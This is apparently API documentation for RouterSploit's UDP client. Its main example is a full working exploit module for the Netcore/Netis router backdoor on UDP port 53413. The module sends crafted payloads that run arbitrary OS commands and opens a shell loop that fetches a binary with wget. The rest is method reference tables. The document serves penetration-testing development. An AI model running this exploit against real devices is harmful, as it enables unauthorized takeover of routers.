# UDP Client

## Example exploit that utilises UDP communication as a client

```python
from routersploit.core.exploit import *
from routersploit.core.udp.udp_client import UDPClient


class Exploit(UDPClient):
    __info__ = {
        "name": "Netcore/Netis UDP 53413 RCE",
        "description": "Exploits Netcore/Netis backdoor functionality that allows "
                       "executing commands on operating system level.",
        "authors": (
            "Tim Yeh, Trend Micro",  # vulnerability discovery
            "Marcin Bury <marcin[at]threat9.com>",  # routersploit module
        ),
        "references": (
            "https://www.seebug.org/vuldb/ssvid-90227",
            "http://blog.trendmicro.com/trendlabs-security-intelligence/netis-routers-leave-wide-open-backdoor/",
        ),
        "devices": (
            "Netcore Router",
            "Netis Router",
        ),
    }

    target = OptIP("", "Target IPv4 or IPv6 address")
    port = OptPort(53413, "Target UDP port")

    def run(self):
        if self.check():
            print_success("Target is vulnerable")
            print_status("Invoking command loop...")
            shell(self, architecture="mipsle", method="wget", location="/var")
        else:
            print_error("Target is not vulnerable")

    def execute(self, cmd):
        cmd = bytes(cmd, "utf-8")

        payload = b"AA\x00\x00AAAA" + cmd + b"\x00"
        udp_client = self.udp_create()
        if udp_client:
            udp_client.send(payload)
            response = udp_client.recv(1024)
            udp_client.close()

            if response:
                return str(response[8:], "utf-8")

        return ""

    @mute
    def check(self):
        response = b""
        payload = b"\x00" * 8

        udp_client = self.udp_create()

        if udp_client:
            udp_client.send(payload)
            response = udp_client.recv(1024)
            udp_client.close()

            if response:
                if response.endswith(b"\xD0\xA5Login:"):
                    return True  # target is vulnerable
                elif response.endswith(b"\x00\x00\x00\x05\x00\x01\x00\x00\x00\x00\x01\x00\x00"):
                    return True  # target is vulnerable

        return False  # target is not vulnerable
```

## UDPClient Methods

### UDPClient.udp_create

**Params**

| Param | Type | Description | Required |
|---|---|---|---|
| target | str | target UDP server IP address | no, default=exploit.target |
| port | int | target UDP server port | no, default=exploit.port |

**Returns**

| Type | Description |
|---|---|
| UDPCli | UDPCli object that is used for communication |

**Example**

```python
udp_client = self.udp_create()
```

## UDPCli Methods

### UDPCli.send

**Params**

| Param | Type | Description | Required |
|---|---|---|---|
| data | bytes | data that should be sent to the server | yes |

**Returns**

| Type | Description |
|---|---|
| bool | True if data was sent, False otherwise |

**Example**

```python
udp_client = self.udp_create()
if udp_client:
    udp_client.send(payload)
    udp_client.close()
```

### UDPCli.recv

**Params**

| Param | Type | Description | Required |
|---|---|---|---|
| num | int | number of bytes that should be received from the server |

**Returns**

| Type | Description |
|---|---|
| bytes | bytes received from the server |

**Example**

```python
udp_client = self.udp_create()
if udp_client:
    response = udp_client.recv(1024)
    udp_client.close()
```

### UDPCli.close

**Params**

* None

**Returns**

| Type | Description |
|---|---|
| bool | True if socket was closed successfully, False otherwise

**Example**

```python
udp_client = self.udp_create()
if udp_client:
    udp_client.close()
```
